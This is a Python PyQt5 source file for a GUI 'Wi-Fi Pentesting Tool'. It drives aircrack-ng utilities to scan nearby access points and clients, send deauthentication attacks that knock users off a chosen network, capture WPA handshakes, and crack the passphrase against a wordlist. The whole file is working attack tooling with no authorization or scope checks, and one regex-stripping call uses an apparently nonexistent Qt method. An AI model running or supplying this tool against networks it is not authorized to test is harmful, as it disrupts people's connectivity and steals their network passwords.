import sys, os, subprocess, csv, glob
from PyQt5 import QtWidgets, QtCore

class WifiPentestTool(QtWidgets.QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("Wi-Fi Pentesting Tool")
        self.resize(800, 600)
        central_widget = QtWidgets.QWidget(self)
        self.setCentralWidget(central_widget)
        main_layout = QtWidgets.QVBoxLayout(central_widget)
        
        # State variables
        self.monitor_interface = None   # e.g. "wlan0mon"
        self.base_interface = None      # e.g. "wlan0"
        self.selected_bssid = None     # currently selected AP BSSID (to retain selection)
        self.handshake_captured = False
        
        # QProcess instances for each external tool
        self.process_scan = QtCore.QProcess(self)
        self.process_deauth = QtCore.QProcess(self)
        self.process_capture = QtCore.QProcess(self)
        self.process_crack = QtCore.QProcess(self)
        # Merge stdout and stderr for processes where we want combined output
        self.process_deauth.setProcessChannelMode(QtCore.QProcess.MergedChannels)
        self.process_crack.setProcessChannelMode(QtCore.QProcess.MergedChannels)
        # (process_scan and process_capture we handle stdout/stderr separately)
        
        # ========== 1. Scan for Networks Section ==========
        group_scan = QtWidgets.QGroupBox("1. Scan for Networks")
        scan_layout = QtWidgets.QVBoxLayout(group_scan)
        top_scan_bar = QtWidgets.QHBoxLayout()
        scan_layout.addLayout(top_scan_bar)
        lbl_iface = QtWidgets.QLabel("Interface:")
        top_scan_bar.addWidget(lbl_iface)
        self.combo_iface = QtWidgets.QComboBox()
        # Populate interface list (wireless interfaces)
        self._populate_interfaces()
        top_scan_bar.addWidget(self.combo_iface)
        self.btn_start_scan = QtWidgets.QPushButton("Start Scan")
        self.btn_stop_scan = QtWidgets.QPushButton("Stop Scan")
        self.btn_stop_scan.setEnabled(False)
        top_scan_bar.addWidget(self.btn_start_scan)
        top_scan_bar.addWidget(self.btn_stop_scan)
        # APs Table
        self.table_aps = QtWidgets.QTableWidget(0, 5)
        self.table_aps.setHorizontalHeaderLabels(["ESSID", "BSSID", "Channel", "Encrypt", "Power"])
        self.table_aps.horizontalHeader().setStretchLastSection(True)
        self.table_aps.setEditTriggers(QtWidgets.QTableWidget.NoEditTriggers)
        self.table_aps.setSelectionBehavior(QtWidgets.QTableWidget.SelectRows)
        self.table_aps.setSelectionMode(QtWidgets.QTableWidget.SingleSelection)
        scan_layout.addWidget(self.table_aps)
        # Clients Table
        self.table_clients = QtWidgets.QTableWidget(0, 2)
        self.table_clients.setHorizontalHeaderLabels(["Client MAC", "Power"])
        self.table_clients.horizontalHeader().setStretchLastSection(True)
        self.table_clients.setEditTriggers(QtWidgets.QTableWidget.NoEditTriggers)
        self.table_clients.setSelectionBehavior(QtWidgets.QTableWidget.SelectRows)
        self.table_clients.setSelectionMode(QtWidgets.QTableWidget.SingleSelection)
        scan_layout.addWidget(QtWidgets.QLabel("Associated Clients:"))
        scan_layout.addWidget(self.table_clients)
        # Scan log output (small text area for status)
        self.txt_scan_log = QtWidgets.QPlainTextEdit()
        self.txt_scan_log.setReadOnly(True)
        self.txt_scan_log.setMaximumHeight(50)
        scan_layout.addWidget(self.txt_scan_log)
        main_layout.addWidget(group_scan)
        
        # ========== 2. Deauth Attack Section ==========
        group_deauth = QtWidgets.QGroupBox("2. Deauthentication Attack")
        deauth_layout = QtWidgets.QVBoxLayout(group_deauth)
        form_deauth = QtWidgets.QFormLayout()
        self.input_deauth_bssid = QtWidgets.QLineEdit()
        self.input_deauth_client = QtWidgets.QLineEdit()
        self.input_deauth_channel = QtWidgets.QLineEdit()
        form_deauth.addRow("Target BSSID:", self.input_deauth_bssid)
        form_deauth.addRow("Client MAC (opt):", self.input_deauth_client)
        form_deauth.addRow("Channel:", self.input_deauth_channel)
        deauth_layout.addLayout(form_deauth)
        btns_deauth_layout = QtWidgets.QHBoxLayout()
        self.btn_start_deauth = QtWidgets.QPushButton("Deauth Attack")
        btns_deauth_layout.addWidget(self.btn_start_deauth)
        # (Optionally, we could have a Stop Deauth button if needed, but not in initial spec)
        deauth_layout.addLayout(btns_deauth_layout)
        self.txt_deauth_log = QtWidgets.QPlainTextEdit()
        self.txt_deauth_log.setReadOnly(True)
        self.txt_deauth_log.setMaximumBlockCount(1000)  # limit log history if needed
        deauth_layout.addWidget(self.txt_deauth_log)
        main_layout.addWidget(group_deauth)
        
        # ========== 3. Handshake Capture Section ==========
        group_handshake = QtWidgets.QGroupBox("3. Handshake Capture")
        hs_layout = QtWidgets.QVBoxLayout(group_handshake)
        form_hs = QtWidgets.QFormLayout()
        self.input_hs_bssid = QtWidgets.QLineEdit()
        self.input_hs_client = QtWidgets.QLineEdit()
        self.input_hs_channel = QtWidgets.QLineEdit()
        form_hs.addRow("Target BSSID:", self.input_hs_bssid)
        form_hs.addRow("Client MAC (opt):", self.input_hs_client)
        form_hs.addRow("Channel:", self.input_hs_channel)
        hs_layout.addLayout(form_hs)
        btns_hs_layout = QtWidgets.QHBoxLayout()
        self.btn_start_capture = QtWidgets.QPushButton("Capture Handshake")
        self.btn_stop_capture = QtWidgets.QPushButton("Stop Capture")
        self.btn_stop_capture.setEnabled(False)
        btns_hs_layout.addWidget(self.btn_start_capture)
        btns_hs_layout.addWidget(self.btn_stop_capture)
        hs_layout.addLayout(btns_hs_layout)
        self.txt_capture_log = QtWidgets.QPlainTextEdit()
        self.txt_capture_log.setReadOnly(True)
        self.txt_capture_log.setMaximumBlockCount(500)
        hs_layout.addWidget(self.txt_capture_log)
        main_layout.addWidget(group_handshake)
        
        # ========== 4. Crack Password Section ==========
        group_crack = QtWidgets.QGroupBox("4. Crack Password")
        crack_layout = QtWidgets.QVBoxLayout(group_crack)
        form_crack = QtWidgets.QFormLayout()
        # Handshake file input with Browse
        file_hs_layout = QtWidgets.QHBoxLayout()
        self.input_handshake_file = QtWidgets.QLineEdit()
        btn_browse_hs = QtWidgets.QPushButton("Browse")
        file_hs_layout.addWidget(self.input_handshake_file)
        file_hs_layout.addWidget(btn_browse_hs)
        form_crack.addRow("Handshake .cap file:", file_hs_layout)
        # Wordlist file input with Browse
        file_wl_layout = QtWidgets.QHBoxLayout()
        self.input_wordlist = QtWidgets.QLineEdit()
        btn_browse_wl = QtWidgets.QPushButton("Browse")
        file_wl_layout.addWidget(self.input_wordlist)
        file_wl_layout.addWidget(btn_browse_wl)
        form_crack.addRow("Wordlist file:", file_wl_layout)
        crack_layout.addLayout(form_crack)
        self.btn_start_crack = QtWidgets.QPushButton("Crack WPA Password")
        crack_layout.addWidget(self.btn_start_crack)
        self.txt_crack_log = QtWidgets.QPlainTextEdit()
        self.txt_crack_log.setReadOnly(True)
        crack_layout.addWidget(self.txt_crack_log)
        main_layout.addWidget(group_crack)
        
        # Connect button signals to their handlers
        self.btn_start_scan.clicked.connect(self.start_scan)
        self.btn_stop_scan.clicked.connect(self.stop_scan)
        self.table_aps.cellClicked.connect(self.on_ap_selected)
        self.table_clients.cellClicked.connect(self.on_client_selected)
        self.btn_start_deauth.clicked.connect(self.start_deauth)
        self.btn_start_capture.clicked.connect(self.start_capture)
        self.btn_stop_capture.clicked.connect(self.stop_capture)
        self.btn_start_crack.clicked.connect(self.start_crack)
        btn_browse_hs.clicked.connect(self.browse_handshake_file)
        btn_browse_wl.clicked.connect(self.browse_wordlist_file)
        
        # Connect QProcess signals to handlers
        # (Note: scan uses a timer to parse CSV, capture uses readyRead signals)
        self.process_deauth.readyReadStandardOutput.connect(self.on_deauth_output)
        self.process_deauth.finished.connect(self.on_deauth_finished)
        self.process_capture.readyReadStandardOutput.connect(self.on_capture_output)
        self.process_capture.readyReadStandardError.connect(self.on_capture_error)
        self.process_capture.finished.connect(self.on_capture_finished)
        self.process_crack.readyReadStandardOutput.connect(self.on_crack_output)
        self.process_crack.finished.connect(self.on_crack_finished)
        
        # Timer for scanning (to update AP list periodically)
        self.scan_timer = QtCore.QTimer(self)
        self.scan_timer.timeout.connect(self.update_ap_list)
        
    def _populate_interfaces(self):
        """Populate the interface combo box with likely wireless interfaces."""
        # Try using iw dev to list wireless interfaces
        try:
            result = subprocess.check_output(["iw", "dev"], stderr=subprocess.STDOUT).decode()
        except Exception:
            result = ""
        interfaces = []
        for line in result.splitlines():
            line = line.strip()
            if line.startswith("Interface"):
                _, iface = line.split()
                interfaces.append(iface)
        # If iw didn't find any, fall back to looking at /sys/class/net
        if not interfaces:
            try:
                all_ifaces = os.listdir("/sys/class/net")
                # Filter out obvious non-wireless (no wireless directory)
                interfaces = [iface for iface in all_ifaces if os.path.isdir(f"/sys/class/net/{iface}/wireless")]
            except Exception:
                interfaces = []
        if not interfaces:
            interfaces = ["wlan0"]  # Fallback guess
        self.combo_iface.addItems(interfaces)
        
    def start_scan(self):
        """Start scanning for Wi-Fi networks using airodump-ng."""
        iface = self.combo_iface.currentText().strip()
        if not iface:
            self._log(self.txt_scan_log, "[-] No interface selected for scanning.")
            return
        # If a scan or capture is already running, do nothing
        if self.process_scan.state() != QtCore.QProcess.NotRunning:
            self._log(self.txt_scan_log, "[!] Scan already in progress.")
            return
        # Ensure monitor mode is enabled on the interface
        if not self._enable_monitor_mode(iface):
            self._log(self.txt_scan_log, "[-] Failed to enable monitor mode on interface.")
            return
        # At this point, self.monitor_interface is set (e.g. wlan0mon)
        mon_iface = self.monitor_interface
        self._log(self.txt_scan_log, f"[+] Monitor mode enabled on {mon_iface}. Starting scan...")
        # Remove any old scan output files
        try:
            for f in glob.glob("/tmp/scan-*"):
                os.remove(f)
        except Exception:
            pass
        # Start airodump-ng in scanning mode (hopping channels) and writing CSV output
        # Using --write-interval 1 to frequently update the CSV, and output-format csv
        args = ["airodump-ng", "--write-interval", "1", "--output-format", "csv", "-w", "/tmp/scan", mon_iface]
        # We don't capture stdout (it's curses output); just run silently
        self.process_scan.start("airodump-ng", args[1:])  # (QProcess requires program and arguments separately)
        if not self.process_scan.waitForStarted(2000):  # wait a moment to ensure it started
            self._log(self.txt_scan_log, "[-] Failed to start airodump-ng for scanning.")
            return
        # Update UI elements
        self.btn_start_scan.setEnabled(False)
        self.btn_stop_scan.setEnabled(True)
        # Start timer to periodically read the CSV and update tables
        self.scan_timer.start(2000)
        self._log(self.txt_scan_log, "[*] Scanning for networks... (stop to finish)")
        
    def stop_scan(self):
        """Stop the ongoing network scan."""
        if self.process_scan.state() != QtCore.QProcess.NotRunning:
            self.process_scan.terminate()
            self.process_scan.waitForFinished(1000)  # wait up to 1s for graceful termination
            if self.process_scan.state() != QtCore.QProcess.NotRunning:
                self.process_scan.kill()  # force kill if needed
        self.scan_timer.stop()
        # Clear clients table since scanning is stopping
        self.table_clients.setRowCount(0)
        self._log(self.txt_scan_log, "[*] Scanning stopped.")
        self.btn_start_scan.setEnabled(True)
        self.btn_stop_scan.setEnabled(False)
        
    def update_ap_list(self):
        """Periodically update the AP and client tables by parsing airodump CSV output."""
        csv_path = "/tmp/scan-01.csv"
        if not os.path.exists(csv_path):
            return  # file not yet created or missing
        try:
            with open(csv_path, "r") as f:
                content = f.read()
        except Exception:
            return
        ap_list, clients_map = self._parse_airodump_csv(content)
        # Update AP table
        selected_bssid = self.selected_bssid
        self.table_aps.setRowCount(len(ap_list))
        row_index = 0
        found_selected = False
        for fields in ap_list:
            # fields is list of CSV columns for an AP
            bssid = fields[0].strip()
            essid = fields[13].strip()
            channel = fields[3].strip()
            privacy = fields[5].strip()
            auth = fields[7].strip()
            power = fields[8].strip()
            # Construct encryption display (e.g. WPA2-PSK, WEP, Open)
            if privacy == "OPN":
                enc = "Open"
            else:
                enc = privacy
                if auth:
                    if auth == "PSK":
                        enc = privacy + "-PSK"
                    elif auth != privacy:
                        enc = privacy + "-" + auth
            # Add to table
            self.table_aps.setItem(row_index, 0, QtWidgets.QTableWidgetItem(essid if essid else "<hidden>"))
            self.table_aps.setItem(row_index, 1, QtWidgets.QTableWidgetItem(bssid))
            self.table_aps.setItem(row_index, 2, QtWidgets.QTableWidgetItem(channel))
            self.table_aps.setItem(row_index, 3, QtWidgets.QTableWidgetItem(enc))
            self.table_aps.setItem(row_index, 4, QtWidgets.QTableWidgetItem(power))
            # If this row corresponds to previously selected BSSID, mark it selected
            if selected_bssid and bssid == selected_bssid:
                self.table_aps.selectRow(row_index)
                found_selected = True
            row_index += 1
        # If previously selected AP is no longer present, clear selection and clients
        if selected_bssid and not found_selected:
            self.table_aps.clearSelection()
            self.selected_bssid = None
            self.table_clients.setRowCount(0)
        # Update clients table for currently selected AP (if still selected)
        if self.selected_bssid and self.selected_bssid in clients_map:
            self._populate_clients_table(self.selected_bssid, clients_map)
        else:
            # No AP selected or no clients for selected AP
            self.table_clients.setRowCount(0)
            
    def on_ap_selected(self, row, col):
        """Handle selection of an AP in the AP table."""
        # Get BSSID and channel of the selected AP
        bssid_item = self.table_aps.item(row, 1)
        chan_item = self.table_aps.item(row, 2)
        if not bssid_item or not chan_item:
            return
        bssid = bssid_item.text()
        channel = chan_item.text()
        self.selected_bssid = bssid
        # Auto-fill the BSSID and channel in deauth and handshake sections
        self.input_deauth_bssid.setText(bssid)
        self.input_deauth_channel.setText(channel)
        self.input_hs_bssid.setText(bssid)
        self.input_hs_channel.setText(channel)
        # Update client table for this AP if data available
        # We might not have latest clients_map here; parse current file instead:
        try:
            with open("/tmp/scan-01.csv", "r") as f:
                content = f.read()
        except Exception:
            content = ""
        ap_list, clients_map = self._parse_airodump_csv(content)
        self._populate_clients_table(bssid, clients_map)
        
    def _populate_clients_table(self, ap_bssid, clients_map):
        """Populate the clients table with stations for a given AP BSSID."""
        clients = clients_map.get(ap_bssid, [])
        self.table_clients.setRowCount(len(clients))
        for i, (st_mac, pwr) in enumerate(clients):
            self.table_clients.setItem(i, 0, QtWidgets.QTableWidgetItem(st_mac))
            self.table_clients.setItem(i, 1, QtWidgets.QTableWidgetItem(pwr))
        # If a client is selected, do nothing else (we only update list). Selection remains until changed.
        
    def on_client_selected(self, row, col):
        """Handle selection of a client in the clients table."""
        client_item = self.table_clients.item(row, 0)
        if not client_item:
            return
        client_mac = client_item.text()
        # Auto-fill client MAC in deauth and handshake sections
        self.input_deauth_client.setText(client_mac)
        self.input_hs_client.setText(client_mac)
        
    def start_deauth(self):
        """Start a deauthentication attack using aireplay-ng."""
        # Make sure an AP is selected or specified
        bssid = self.input_deauth_bssid.text().strip()
        if not bssid:
            QtWidgets.QMessageBox.warning(self, "Deauth Attack", "Please specify a target BSSID (AP) to deauthenticate.")
            return
        # Ensure monitor mode is on (enable if not already)
        iface = self.combo_iface.currentText().strip()
        if not iface:
            iface = self.base_interface or ""
        if not iface:
            QtWidgets.QMessageBox.warning(self, "Deauth Attack", "No interface selected.")
            return
        if not self.monitor_interface:
            # If monitor not yet enabled this session, do it now
            if not self._enable_monitor_mode(iface):
                self._log(self.txt_deauth_log, "[-] Failed to enable monitor mode; cannot send deauth.")
                return
        mon_iface = self.monitor_interface
        # If a scan is currently running, stop it before deauth (to avoid channel conflicts)
        if self.process_scan.state() != QtCore.QProcess.NotRunning:
            self.stop_scan()
        # Determine channel and set interface to that channel
        chan_str = self.input_deauth_channel.text().strip()
        if chan_str:
            try:
                # Use iw to set channel (requires root, which we assume we have)
                subprocess.run(["iw", "dev", mon_iface, "set", "channel", chan_str], check=False)
            except Exception as e:
                self._log(self.txt_deauth_log, f"[!] Warning: failed to set channel {chan_str} on {mon_iface}: {e}")
        # Build aireplay-ng command
        packet_count = 5  # default deauth count
        count_str = "5"
        # Allow user to specify packet count via client MAC field (as a trick: if they put a number there?) 
        # Instead, we could extend UI with a field for count. For now, use a reasonable default or parse an optional field.
        # (Not explicitly in UI, so using default 5 or continuous if user left client field as "all"? But let's assume 5.)
        # TODO: In a refined UI, add a spinbox for packet count.
        try:
            # If user typed "0" in client MAC field (to indicate broadcast?), interpret as continuous
            count_str = "0" if self.input_deauth_client.text().strip() == "0" else "5"
        except:
            count_str = "5"
        packet_count = count_str  # string format for QProcess
        client_mac = self.input_deauth_client.text().strip()
        # Prepare process
        args = ["aireplay-ng", "-0", packet_count, "-a", bssid]
        if client_mac:
            if client_mac == "0":
                client_mac = ""  # if "0" was used symbolically, ignore it (meaning broadcast)
            else:
                args += ["-c", client_mac]
        args.append(mon_iface)
        self._log(self.txt_deauth_log, f"[+] Starting deauth attack on {bssid}" + (f" (targeting {client_mac})" if client_mac else " (broadcast to all clients)") + f", count={packet_count}...")
        # Start process
        self.process_deauth.start(args[0], args[1:])
        if not self.process_deauth.waitForStarted(1000):
            self._log(self.txt_deauth_log, "[-] Failed to start aireplay-ng for deauth.")
            return
        # (No explicit button state changes for deauth since it’s quick or continuous, we handle completion in signal)
        
    def on_deauth_output(self):
        """Read output from aireplay-ng (deauth) and append to log."""
        data = self.process_deauth.readAllStandardOutput().data()
        text = data.decode(errors='ignore')
        if text:
            self.txt_deauth_log.appendPlainText(text.strip())
        
    def on_deauth_finished(self):
        """Called when aireplay-ng deauth process finishes or is stopped."""
        exit_code = self.process_deauth.exitCode()
        if exit_code == 0:
            self._log(self.txt_deauth_log, "[*] Deauth attack completed.")
        else:
            # Non-zero exit might indicate it was killed or an error
            self._log(self.txt_deauth_log, "[*] Deauth process terminated.")
        
    def start_capture(self):
        """Start capturing a WPA handshake with airodump-ng on target AP."""
        bssid = self.input_hs_bssid.text().strip()
        channel = self.input_hs_channel.text().strip()
        if not bssid or not channel:
            QtWidgets.QMessageBox.warning(self, "Handshake Capture", "Please specify target BSSID and channel for handshake capture.")
            return
        # Ensure monitor mode on
        iface = self.combo_iface.currentText().strip()
        if not self.monitor_interface:
            if not self._enable_monitor_mode(iface):
                self._log(self.txt_capture_log, "[-] Monitor mode enabling failed; cannot capture handshake.")
                return
        mon_iface = self.monitor_interface
        # Stop any active scanning
        if self.process_scan.state() != QtCore.QProcess.NotRunning:
            self.stop_scan()
        # Remove any previous handshake capture files to start fresh
        for f in glob.glob("/tmp/handshake-*"):
            try: os.remove(f)
            except: pass
        self.handshake_captured = False
        # Build airodump-ng command for focused capture
        prefix = "/tmp/handshake"
        args = ["airodump-ng", "-c", channel, "--bssid", bssid, "--output-format", "pcap", "-w", prefix, mon_iface]
        # (Using only pcap output to get .cap file; suppress csv/netxml to reduce overhead)
        self._log(self.txt_capture_log, f"[+] Starting handshake capture on channel {channel} for AP {bssid}...")
        self.process_capture.start(args[0], args[1:])
        if not self.process_capture.waitForStarted(2000):
            self._log(self.txt_capture_log, "[-] Failed to start airodump-ng for handshake capture.")
            return
        # Update UI buttons
        self.btn_start_capture.setEnabled(False)
        self.btn_stop_capture.setEnabled(True)
        self._log(self.txt_capture_log, "[*] Listening for WPA handshake... perform a deauth if clients are connected.")
        
    def stop_capture(self):
        """Manually stop the handshake capture (if user clicks 'Stop Capture')."""
        if self.process_capture.state() != QtCore.QProcess.NotRunning:
            self.process_capture.terminate()
            self.process_capture.waitForFinished(1000)
            if self.process_capture.state() != QtCore.QProcess.NotRunning:
                self.process_capture.kill()
        self.btn_start_capture.setEnabled(True)
        self.btn_stop_capture.setEnabled(False)
        if not self.handshake_captured:
            self._log(self.txt_capture_log, "[*] Handshake capture stopped by user (no handshake captured).")
        
    def on_capture_output(self):
        """Monitor airodump-ng output for handshake capture."""
        data = self.process_capture.readAllStandardOutput().data()
        text = data.decode(errors='ignore')
        # Strip ANSI escape sequences (airodump uses curses)
        # Simple approach: remove ESC[...] patterns
        text_clean = QtCore.QRegularExpression("\x1B\\[[0-9;]*[A-Za-z]").match(text).remove() if text else text
        if text_clean and "WPA handshake" in text_clean:
            # Handshake detected
            self.handshake_captured = True
            bssid = self.input_hs_bssid.text().strip()
            self._log(self.txt_capture_log, f"[+] WPA handshake captured for BSSID {bssid}!")
            # Stop the capture process
            self.process_capture.terminate()
            # Also stop any ongoing deauth attack if it was continuous
            if self.process_deauth.state() != QtCore.QProcess.NotRunning:
                self.process_deauth.terminate()
                self._log(self.txt_deauth_log, "[*] Stopped deauth attack after capturing handshake.")
            # Re-enable buttons
            self.btn_start_capture.setEnabled(True)
            self.btn_stop_capture.setEnabled(False)
            # Populate handshake file path in crack section for convenience
            cap_file = "/tmp/handshake-01.cap"
            if os.path.exists(cap_file):
                self.input_handshake_file.setText(cap_file)
        
    def on_capture_error(self):
        """Handle error output from airodump-ng (capture)."""
        data = self.process_capture.readAllStandardError().data()
        text = data.decode(errors='ignore')
        if text:
            # Log any error messages (e.g., fixed channel -1 or interface issues)
            self._log(self.txt_capture_log, text.strip())
        
    def on_capture_finished(self):
        """Cleanup after handshake capture process ends."""
        # Ensure the buttons are toggled (in case capture ended without handshake or by user)
        self.btn_start_capture.setEnabled(True)
        self.btn_stop_capture.setEnabled(False)
        # If handshake was captured, we already handled in output signal; if not, we log below:
        if not self.handshake_captured:
            self._log(self.txt_capture_log, "[-] Handshake capture finished without finding a handshake.")
        
    def start_crack(self):
        """Start WPA key cracking with aircrack-ng using the provided wordlist."""
        cap_file = self.input_handshake_file.text().strip()
        wordlist = self.input_wordlist.text().strip()
        if not cap_file or not wordlist:
            QtWidgets.QMessageBox.warning(self, "Crack WPA", "Please specify both handshake .cap file and wordlist.")
            return
        if not os.path.exists(cap_file):
            QtWidgets.QMessageBox.warning(self, "Crack WPA", f"The handshake file '{cap_file}' was not found.")
            return
        if not os.path.exists(wordlist):
            QtWidgets.QMessageBox.warning(self, "Crack WPA", f"The wordlist file '{wordlist}' was not found.")
            return
        # If any other cracking process is running, avoid starting another
        if self.process_crack.state() != QtCore.QProcess.NotRunning:
            self._log(self.txt_crack_log, "[!] Crack process already running.")
            return
        # Build aircrack-ng command
        args = ["aircrack-ng", "-w", wordlist, cap_file]
        self._log(self.txt_crack_log, f"[+] Starting aircrack-ng on {cap_file} with wordlist {wordlist}...")
        self.process_crack.start(args[0], args[1:])
        if not self.process_crack.waitForStarted(1000):
            self._log(self.txt_crack_log, "[-] Failed to start aircrack-ng.")
            return
        # (We keep the crack button enabled in case user wants to run again after finish, no separate stop button)
        
    def on_crack_output(self):
        """Read output from aircrack-ng and display in cracking log."""
        data = self.process_crack.readAllStandardOutput().data()
        text = data.decode(errors='ignore')
        if text:
            self.txt_crack_log.appendPlainText(text.strip())
        
    def on_crack_finished(self):
        """Called when aircrack-ng finishes (either found key or exhausted list)."""
        exit_code = self.process_crack.exitCode()
        if exit_code == 0:
            # aircrack returns 0 either when key found or when it exhausts without finding (still exit 0 in latest versions).
            # We can scan the output text for "KEY FOUND" to differentiate.
            log_text = self.txt_crack_log.toPlainText()
            if "KEY FOUND!" in log_text or "Found" in log_text:
                self._log(self.txt_crack_log, "[+] WPA key crack completed – key found!")
            else:
                self._log(self.txt_crack_log, "[-] WPA key not found (passphrase not in wordlist).")
        else:
            self._log(self.txt_crack_log, "[-] Aircrack-ng exited with an error or was terminated.")
        
    def browse_handshake_file(self):
        """Open file dialog to select a handshake .cap file."""
        filepath, _ = QtWidgets.QFileDialog.getOpenFileName(self, "Select Handshake .cap File", "", "Capture Files (*.cap *.pcap);;All Files (*)")
        if filepath:
            self.input_handshake_file.setText(filepath)
        
    def browse_wordlist_file(self):
        """Open file dialog to select a wordlist file."""
        filepath, _ = QtWidgets.QFileDialog.getOpenFileName(self, "Select Wordlist File", "", "Text Files (*.txt);;All Files (*)")
        if filepath:
            self.input_wordlist.setText(filepath)
        
    def _enable_monitor_mode(self, iface):
        """Enable monitor mode on the given interface using airmon-ng. Returns True on success."""
        self._log(self.txt_scan_log, f"[*] Enabling monitor mode on {iface}...")
        self.base_interface = iface
        # Kill interfering processes first (airmon-ng check kill)
        try:
            subprocess.run(["airmon-ng", "check", "kill"], check=False, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except Exception:
            pass
        try:
            output = subprocess.check_output(["airmon-ng", "start", iface], stderr=subprocess.STDOUT).decode()
        except subprocess.CalledProcessError as e:
            output = e.output.decode() if e.output else ""
        # Find the monitor interface name in output
        mon_iface = None
        for line in output.splitlines():
            if "monitor mode enabled" in line:
                # line format example: "(monitor mode enabled on wlan0mon)"
                # Extract the text between 'on ' and ')'
                start = line.find("on ")
                end = line.find(")")
                if start != -1 and end != -1:
                    mon_iface = line[start+3:end].strip()
        if mon_iface:
            self.monitor_interface = mon_iface
            return True
        else:
            # If not found in output, monitor might already be enabled or error occurred
            # Check if interface+ "mon" exists
            if os.path.isdir(f"/sys/class/net/{iface}mon"):
                self.monitor_interface = iface + "mon"
                return True
            # If using newer airmon-ng that doesn't create mon suffix (uses same iface in monitor mode)
            # Check if interface itself is in monitor mode via /sys or iwconfig
            try:
                mode = subprocess.check_output(["iwconfig", iface], stderr=subprocess.STDOUT).decode()
                if "Mode:Monitor" in mode or "mode monitor" in mode.lower():
                    self.monitor_interface = iface
                    return True
            except Exception:
                pass
            self._log(self.txt_scan_log, "[-] airmon-ng failed to enable monitor mode.\n" + output)
            return False
        
    def _parse_airodump_csv(self, content):
        """Parse airodump-ng CSV content into AP list and clients map."""
        lines = content.splitlines()
        ap_lines = []
        station_lines = []
        station_idx = None
        for i, line in enumerate(lines):
            if line.strip().startswith("Station MAC"):
                station_idx = i
                break
        if station_idx is not None:
            # Lines 1 to station_idx-1 are AP lines (skip header at 0)
            ap_lines = [ln for ln in lines[1:station_idx] if ln.strip() and not all(c in ', ' for c in ln)]
            station_lines = [ln for ln in lines[station_idx+1:] if ln.strip() and not all(c in ', ' for c in ln)]
        else:
            ap_lines = [ln for ln in lines[1:] if ln.strip() and not all(c in ', ' for c in ln)]
            station_lines = []
        ap_list = []
        for ln in ap_lines:
            try:
                fields = next(csv.reader([ln]))
            except Exception:
                continue
            ap_list.append(fields)
        clients_map = {}
        for ln in station_lines:
            try:
                fields = next(csv.reader([ln]))
            except Exception:
                continue
            if len(fields) < 6:
                continue
            st_mac = fields[0].strip()
            st_bssid = fields[5].strip()
            if not st_bssid or st_bssid.startswith("("):
                # Skip unassociated or invalid entries
                continue
            # Only consider stations associated with an AP in our list (optional filter)
            # If an AP list is provided, ensure st_bssid is one of them
            if any(st_bssid == ap[0].strip() for ap in ap_list):
                power = fields[3].strip() if len(fields) > 3 else ""
                if st_bssid not in clients_map:
                    clients_map[st_bssid] = []
                clients_map[st_bssid].append((st_mac, power))
        return ap_list, clients_map
        
    def _log(self, widget, message):
        """Helper to append a message to a log widget (QPlainTextEdit)."""
        widget.appendPlainText(message)
        
    def closeEvent(self, event):
        """Handle application exit: stop processes and restore settings."""
        # Stop any running processes
        try:
            if self.process_scan.state() != QtCore.QProcess.NotRunning:
                self.process_scan.kill()
            if self.process_deauth.state() != QtCore.QProcess.NotRunning:
                self.process_deauth.kill()
            if self.process_capture.state() != QtCore.QProcess.NotRunning:
                self.process_capture.kill()
            if self.process_crack.state() != QtCore.QProcess.NotRunning:
                self.process_crack.kill()
        except Exception:
            pass
        # Stop monitor mode if enabled
        if self.monitor_interface:
            try:
                subprocess.run(["airmon-ng", "stop", self.monitor_interface], check=False, stdout=subprocess.DEVNULL)
            except Exception:
                pass
        # Restart NetworkManager if it was killed
        try:
            subprocess.run(["systemctl", "start", "NetworkManager"], check=False)
        except Exception:
            try:
                subprocess.run(["service", "NetworkManager", "start"], check=False)
            except Exception:
                pass
        event.accept()

# Run the application
if __name__ == "__main__":
    # It is assumed this script is run with root privileges for airmon/aireplay usage
    if os.geteuid() != 0:
        print("Warning: This tool should be run as root for full functionality.")
    app = QtWidgets.QApplication(sys.argv)
    window = WifiPentestTool()
    window.show()
    sys.exit(app.exec_())